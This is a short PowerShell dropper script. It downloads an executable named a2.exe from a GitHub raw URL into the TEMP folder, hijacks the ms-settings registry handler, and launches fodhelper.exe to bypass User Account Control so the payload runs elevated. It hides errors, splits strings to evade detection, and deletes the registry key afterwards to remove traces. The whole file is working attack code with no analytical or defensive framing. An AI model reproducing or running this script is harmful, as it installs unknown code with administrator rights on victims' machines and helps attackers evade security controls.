$ErrorActionPreference = 'SilentlyContinue'
$u = 'https://raw.githubusercontent.com/sgdfgdfgdfgdf1321/gfgdfgdfgdfgd/main/a2.exe'
$f = Join-Path $env:TEMP 'a2.exe'
iwr $u -OutFile $f -UseBasicParsing
if (-not (Test-Path $f)) { exit 1 }
$p = 'Soft' + 'ware\Classes\ms-' + 'settings\Shell\Open\com' + 'mand'
$rk = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($p)
$rk.SetValue('', '"' + $f + '"')
$rk.SetValue('DelegateExecute', '')
$rk.Close()
Start-Process (('fod' + 'helper') + '.exe')
Start-Sleep -Milliseconds 1800
if (-not (Get-Process -Name 'a2' -ErrorAction SilentlyContinue)) {
    Start-Process -FilePath $f -Verb RunAs
}
Start-Sleep -Milliseconds 500
[Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree(('Soft' + 'ware\Classes\ms-' + 'settings')) 2>$null
